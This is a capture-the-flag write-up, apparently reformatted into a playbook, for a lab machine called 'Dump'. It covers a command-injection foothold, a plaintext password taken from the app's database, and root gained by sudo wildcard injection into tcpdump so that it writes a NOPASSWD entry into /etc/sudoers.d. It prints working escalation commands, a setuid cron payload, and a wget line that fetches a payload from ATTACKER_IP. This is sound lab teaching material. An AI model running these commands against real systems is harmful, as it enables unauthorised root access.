# Dump Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F9FF405C204B5801`
> Repository: hax1ng/machines
> Original path: dump/Dump_writeup.md
> Source: https://github.com/hax1ng/machines/blob/dfb6d56e3cdf3b1d52d3ee90b27c688e014c9081/dump/Dump_writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

Starting with a basic port scan: Only two ports open: 22 — SSH (OpenSSH) 80 — Apache with PHP The web app is a simple packet capture tool. You log in, it lets you start a tcpdump capture, and then you can view or download the resulting pcap files. Pretty niche.

## Concept

Reproduce the documented solution for Dump Writeup and recover the flag.

## Objective

Reproduce the documented solution for Dump Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 8/9 snippets parsed; none executed.

## Indicators

- Recon
- Foothold: Zip Command Injection → www-data
- Lateral Movement: www-data → fritz (User Flag)
- Lateral Movement: www-data → fritz (User Flag) (command 2)

## Tools

nmap, wget, python, file, tcpdump

## Phases

### recon: Recon

Starting with a basic port scan: Only two ports open: 22 — SSH (OpenSSH) 80 — Apache with PHP The web app is a simple packet capture tool. You log in, it lets you start a tcpdump capture, and then you can view or download the resulting pcap files. Pretty niche.

```bash
nmap -sC -sV {target_ip}
```

### exploitation: Foothold: Zip Command Injection → www-data

Poking around the web app, there's a feature that lets you download captures as a .zip. The backend shells out to the zip command and the filename parameter isn't sanitized properly. Classic command injection. By injecting into the filename, we can get code execution as www-data. I dropped a simple PHP webshell: This lands at /var/www/html/downloads/s.php and gives us a shell as www-data.

**Expected:** gives us a shell as www-data.

### lateral_movement: Lateral Movement: www-data → fritz (User Flag)

Once on the box, I poked around and found the app's database: It's world-readable and stores passwords in plaintext (the irony, given the box name references "dumping"). One user stood out: fritz / Passw0rdH4shingIsforNoobZ! Used su to switch to fritz and grabbed the user flag: REDACTED Fritz is in the adm group, which gives read access to various log files — useful later.

```bash
/var/www/database/database.sqlite3
```

### lateral_movement: Lateral Movement: www-data → fritz (User Flag) (command 2)

Once on the box, I poked around and found the app's database: It's world-readable and stores passwords in plaintext (the irony, given the box name references "dumping"). One user stood out: fritz / Passw0rdH4shingIsforNoobZ! Used su to switch to fritz and grabbed the user flag: REDACTED Fritz is in the adm group, which gives read access to various log files — useful later.

```bash
cat /home/fritz/user.txt
```

### privilege_escalation: What sudo gives us

Running sudo -l as www-data shows: So we can run tcpdump as root, but the arguments are locked down: c10 — capture exactly 10 packets w — output path must be under /var/cache/captures/*/[UUID] F — filter file must match a UUID pattern The * wildcard and the UUID character classes [0-9a-f] are the only wiggle room.

**Expected:** (ALL : ALL) NOPASSWD: /usr/bin/tcpdump -c10
    -w/var/cache/captures/*/[UUID]
    -F/var/cache/captures/filter.[UUID]

### analysis: Dead end: /etc/cron.d (the trap)

My first idea was to use a TOCTOU (time-of-check-time-of-use) race condition. tcpdump runs as root, creates the output file, then chowns it to the tcpdump user. By rapidly toggling a symlink between a decoy directory and /etc/cron.d/, you can win the race — the file gets created in the target directory but the chown hits the decoy, leaving a root-owned file in /etc/cron.d/. The race worked perfectly. I embedded a crontab payload in UDP packets: tcpdump captured the packets and wrote a root-owned

**Expected:** * * * * * root chmod u+s /bin/bash
...
Error: bad minute; while reading /etc/cron.d/28960350-...
(*system*28960350-...) ERROR (Syntax error, this crontab file will be ignored)

### privilege_escalation: The real path: sudo wildcard parameter injection → /etc/sudoers.d/

The key insight is that sudo's wildcard matching is more permissive than you'd expect. When the sudoers rule contains wildcards, sudo concatenates the entire command into a single string and uses fnmatch() to match it. Critically, * matches any characters including spaces, which means it can match across argument boundaries. The sudoers rule pattern: What we actually run: The * happily matches x -Z root -r/var/cache/captures/.../pcap_uuid -w/etc/sudoers.d because fnmatch doesn't care about space

```bash
/usr/bin/tcpdump -c10 -w/var/cache/captures/*/[UUID] -F/var/cache/captures/filter.[UUID]
```

**Expected:** output file gets chowned to tcpdump:tcpdump, and sudoers.

### privilege_escalation: The real path: sudo wildcard parameter injection → /etc/sudoers.d/ (command 2)

The key insight is that sudo's wildcard matching is more permissive than you'd expect. When the sudoers rule contains wildcards, sudo concatenates the entire command into a single string and uses fnmatch() to match it. Critically, * matches any characters including spaces, which means it can match across argument boundaries. The sudoers rule pattern: What we actually run: The * happily matches x -Z root -r/var/cache/captures/.../pcap_uuid -w/etc/sudoers.d because fnmatch doesn't care about space

```bash
sudo /usr/bin/tcpdump -c10 \
  -w/var/cache/captures/x \
  -Z root \
  -r/var/cache/captures/534ce8b9-.../pcap_uuid \
  -w/etc/sudoers.d/output_uuid \
  -F/var/cache/captures/filter.filter_uuid
```

**Expected:** output file gets chowned to tcpdump:tcpdump, and sudoers.

### analysis: Crafting the payload pcap

The output file in /etc/sudoers.d/ will be a pcap, so it's mostly binary garbage. But here's where sudoers differs from cron: sudo's parser has error recovery built into its yacc grammar. When it hits a line of binary nonsense, it logs a warning, skips to the next newline, and keeps parsing. If it eventually finds a valid sudoers entry, it applies it. So the game is to craft a pcap where our sudoers line sits cleanly on its own line (delimited by 0x0a newline bytes), and the binary headers conta

```python
# Payload embedded in each UDP packet
payload = b"\nwww-data ALL=(ALL:ALL) NOPASSWD: ALL\n"
```

**Expected:** output file in /etc/sudoers.

### analysis: Putting it together

After running, sudo -l confirms the new permissions: The warnings are harmless — sudo found the valid entries and applied them. Now: REDACTED

```bash
# 1. Upload crafted pcap to the target
wget -O /var/cache/captures/534ce8b9-.../abcdef01-2345-6789-abcd-ef0123456789 \
  http://ATTACKER_IP:8893/sudoers.pcap

# 2. Create a BPF filter file (required by the sudo rule)
echo "udp port 9999" > /var/cache/captures/filter.fedcba98-7654-3210-fedc-ba9876543210

# 3. Run the injected command
sudo /usr/bin/tcpdump -c10 \
  -w/var/cache/captures/x \
  -Z root \
  -r/var/cache/captures/534ce8b9-.../abcdef01-2345-6789-abcd-ef0123456789 \
  -w/etc/sudoers.d/aabbccdd-eeff-1122-3344-556677889900 \
  -F/var/cache/captures/filter.fedcba98-7654-3210-fedc-ba9876543210
```

### analysis: Putting it together (command 2)

After running, sudo -l confirms the new permissions: The warnings are harmless — sudo found the valid entries and applied them. Now: REDACTED

```bash
/etc/sudoers.d/aabbccdd-...:1:83: unexpected line break in string
/etc/sudoers.d/aabbccdd-...:3:59: unexpected line break in string
... (10 warnings for binary junk lines)

User www-data may run the following commands on dump:
    (ALL : ALL) NOPASSWD: /usr/bin/tcpdump ...
    (ALL : ALL) NOPASSWD: ALL    ← repeated 10 times
```

### analysis: Putting it together (command 3)

After running, sudo -l confirms the new permissions: The warnings are harmless — sudo found the valid entries and applied them. Now: REDACTED

```bash
sudo cat /root/root.txt
```

## Source

- Repository: `hax1ng/machines`
- Path: `dump/Dump_writeup.md`
- Commit: `dfb6d56e3cdf3b1d52d3ee90b27c688e014c9081`
- URL: https://github.com/hax1ng/machines/blob/dfb6d56e3cdf3b1d52d3ee90b27c688e014c9081/dump/Dump_writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
